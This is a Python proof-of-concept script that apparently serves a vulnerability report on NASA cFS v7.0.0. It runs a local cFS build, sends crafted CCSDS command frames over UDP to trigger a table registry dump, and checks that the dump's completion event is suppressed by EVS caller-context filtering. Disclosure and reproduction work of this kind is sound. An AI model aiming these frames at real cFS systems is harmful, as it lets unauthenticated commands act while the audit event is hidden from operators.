#!/usr/bin/env python3
"""Black-box PoC for EVS caller-context filtering on nasa/cFS v7.0.0."""

from __future__ import annotations

import argparse
import hashlib
import json
import pathlib
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time

UDP_PORT = 1234
READY_MARKER = "CFE_ES_Main entering OPERATIONAL state"
CI_READY_MARKER = "CI_LAB listening on UDP port: 1234"
CONTROL_DEBUG_RE = re.compile(
    r"/CFE_TBL 18:\s+Table Registry entry for 'SCH_LAB\.Schedule' will be telemetered"
)
COMPLETION_EVENT_RE = re.compile(
    r"/CFE_TBL (?:15|22):\s+Successfully (?:overwrote|dumped) Table Registry to '"
)
EXPECTED_TABLES = (
    b"SAMPLE_APP.ExampleTable",
    b"TO_LAB.Subscriptions",
    b"SCH_LAB.Schedule",
)


def sha256(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def build_frame(mid: int, function_code: int, payload: bytes = b"", seq: int = 0) -> bytes:
    """Build the default cFS 8-byte CCSDS command header plus payload."""
    total = 8 + len(payload)
    header = (
        mid.to_bytes(2, "big")
        + (0xC000 | (seq & 0x3FFF)).to_bytes(2, "big")
        + (total - 7).to_bytes(2, "big")
        + bytes([function_code & 0xFF, 0])
    )
    frame = header + payload
    assert len(frame) == total
    return frame


def build_frames() -> dict[str, bytes]:
    frames = {
        "enable_cfe_tbl_debug": build_frame(
            0x1801, 5, b"CFE_TBL".ljust(20, b"\0") + bytes([1, 0]), seq=1
        ),
        "send_registry_control_before": build_frame(
            0x1804, 7, b"SCH_LAB.Schedule".ljust(40, b"\0"), seq=2
        ),
        "dump_registry_trigger": build_frame(
            0x1804, 6, b"/cf/regdump.bin".ljust(64, b"\0"), seq=3
        ),
        "send_registry_control_after": build_frame(
            0x1804, 7, b"SCH_LAB.Schedule".ljust(40, b"\0"), seq=4
        ),
    }
    assert len(frames["enable_cfe_tbl_debug"]) == 30
    assert len(frames["send_registry_control_before"]) == 48
    assert len(frames["dump_registry_trigger"]) == 72
    return frames


class CfsRunner:
    def __init__(self, cfs_build_dir: pathlib.Path) -> None:
        exe = cfs_build_dir / "exe" / "cpu1"
        if not (exe / "core-cpu1").is_file():
            raise RuntimeError(f"core-cpu1 not found under {cfs_build_dir}")
        self._tmp = tempfile.TemporaryDirectory(prefix="chaosark-cfs7-evs-context-")
        self.work = pathlib.Path(self._tmp.name)
        shutil.copytree(exe, self.work, dirs_exist_ok=True, symlinks=True)
        self.lines: list[str] = []
        self._lock = threading.Lock()
        self.proc = subprocess.Popen(
            [str(self.work / "core-cpu1")],
            cwd=self.work,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        self._reader = threading.Thread(target=self._read_output, daemon=True)
        self._reader.start()
        self._wait_ready()

    def _read_output(self) -> None:
        assert self.proc.stdout is not None
        for line in self.proc.stdout:
            with self._lock:
                self.lines.append(line.rstrip("\n"))

    def output(self) -> str:
        with self._lock:
            return "\n".join(self.lines) + ("\n" if self.lines else "")

    def _wait_ready(self, timeout: float = 25.0) -> None:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            out = self.output()
            if "CI: bind socket failed" in out or "CI: create socket failed" in out:
                raise RuntimeError("CI_LAB failed to bind UDP port 1234")
            if READY_MARKER in out and CI_READY_MARKER in out:
                return
            if self.proc.poll() is not None:
                raise RuntimeError(f"core-cpu1 exited before ready ({self.proc.returncode})")
            time.sleep(0.1)
        raise RuntimeError("timed out waiting for upstream cFS readiness")

    def wait_until(self, predicate, timeout: float, description: str) -> None:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            if predicate():
                return
            if self.proc.poll() is not None:
                break
            time.sleep(0.1)
        raise RuntimeError(f"timed out waiting for {description}")

    def close(self) -> str:
        if self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait(timeout=5)
        self._reader.join(timeout=2)
        out = self.output()
        self._tmp.cleanup()
        return out


def send_udp(payload: bytes) -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        return sock.sendto(payload, ("127.0.0.1", UDP_PORT))


def relevant_lines(output: str) -> list[str]:
    return [
        line
        for line in output.splitlines()
        if "/CFE_TBL 18:" in line
        or "/CFE_TBL 22:" in line
        or "/CFE_TBL 15:" in line
        or "CFE_ES_Main entering OPERATIONAL state" in line
        or "successfully" in line.lower()
    ]


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "--cfs-build-dir",
        default="/opt/cfs/build-native",
        type=pathlib.Path,
        help="upstream nasa/cFS build-native directory",
    )
    parser.add_argument("--output-dir", type=pathlib.Path, help="directory for result.json and captured_output.txt")
    parser.add_argument("--quiet-output", action="store_true", help="do not print the full cFS console output")
    args = parser.parse_args()

    frames = build_frames()
    error: str | None = None
    output = ""
    runner: CfsRunner | None = None
    dump_file = pathlib.Path()
    dump_completed = False
    dump_details: dict[str, object] = {
        "path": "/cf/regdump.bin",
        "exists": False,
        "size": 0,
        "sha256": None,
        "contains_expected_tables": False,
    }

    try:
        runner = CfsRunner(args.cfs_build_dir)
        dump_file = runner.work / "cf" / "regdump.bin"
        if dump_file.exists():
            dump_file.unlink()

        send_udp(frames["enable_cfe_tbl_debug"])
        time.sleep(0.25)

        send_udp(frames["send_registry_control_before"])
        runner.wait_until(
            lambda: CONTROL_DEBUG_RE.search(runner.output()) is not None,
            timeout=5.0,
            description="a CFE_TBL DEBUG event emitted in the TBL task context",
        )

        send_udp(frames["dump_registry_trigger"])

        def dump_is_complete() -> bool:
            if not dump_file.is_file():
                return False
            data = dump_file.read_bytes()
            return (
                len(data) > 400
                and b"Table Registry" in data
                and all(name in data for name in EXPECTED_TABLES)
            )

        runner.wait_until(dump_is_complete, timeout=10.0, description="the table registry dump to complete")
        dump_completed = True
        time.sleep(1.0)

        # Confirm CFE_TBL DEBUG events still work after the background dump
        # callback has had time to run.
        send_udp(frames["send_registry_control_after"])
        runner.wait_until(
            lambda: len(CONTROL_DEBUG_RE.findall(runner.output())) >= 2,
            timeout=5.0,
            description="a second CFE_TBL DEBUG control event after the dump",
        )
        time.sleep(0.5)

        data = dump_file.read_bytes()
        dump_details = {
            "path": "/cf/regdump.bin",
            "exists": True,
            "size": len(data),
            "sha256": sha256(data),
            "contains_expected_tables": all(name in data for name in EXPECTED_TABLES),
        }
    except Exception as exc:  # noqa: BLE001 - evidence is returned for any failure
        error = str(exc)
    finally:
        if runner is not None:
            output = runner.close()

    control_count = len(CONTROL_DEBUG_RE.findall(output))
    completion_count = len(COMPLETION_EVENT_RE.findall(output))
    checks = {
        "cfe_tbl_debug_control_before_dump": control_count >= 1,
        "cfe_tbl_debug_control_after_dump": control_count >= 2,
        "registry_dump_completed": dump_completed and bool(dump_details["exists"]),
        "registry_dump_contains_real_tables": bool(dump_details["contains_expected_tables"]),
        "attributed_completion_event_is_suppressed": completion_count == 0,
    }
    predicate = error is None and all(checks.values())
    result = {
        "predicate": predicate,
        "error": error,
        "checks": checks,
        "frames": {
            name: {
                "udp_length": len(data),
                "ccsds_declared_length": int.from_bytes(data[4:6], "big") + 7,
                "sha256": sha256(data),
                "hex": data.hex(),
            }
            for name, data in frames.items()
        },
        "evidence": {
            "cfe_tbl_debug_control_event_count": control_count,
            "cfe_tbl_completion_event_count": completion_count,
            "registry_dump": dump_details,
            "matched_lines": relevant_lines(output),
        },
        "reproduction": {
            "target": "upstream nasa/cFS v7.0.0, native pc-linux build",
            "udp_endpoint": f"127.0.0.1:{UDP_PORT}",
            "poc_sha256": sha256(pathlib.Path(__file__).read_bytes()),
        },
    }

    if args.output_dir:
        args.output_dir.mkdir(parents=True, exist_ok=True)
        (args.output_dir / "captured_output.txt").write_text(output)
        (args.output_dir / "result.json").write_text(json.dumps(result, indent=2, sort_keys=True) + "\n")

    if not args.quiet_output:
        print("===== RAW core-cpu1 OUTPUT =====")
        print(output)
    print("===== RESULT =====")
    print(json.dumps(result, indent=2, sort_keys=True))
    return 0 if predicate else 1


if __name__ == "__main__":
    raise SystemExit(main())
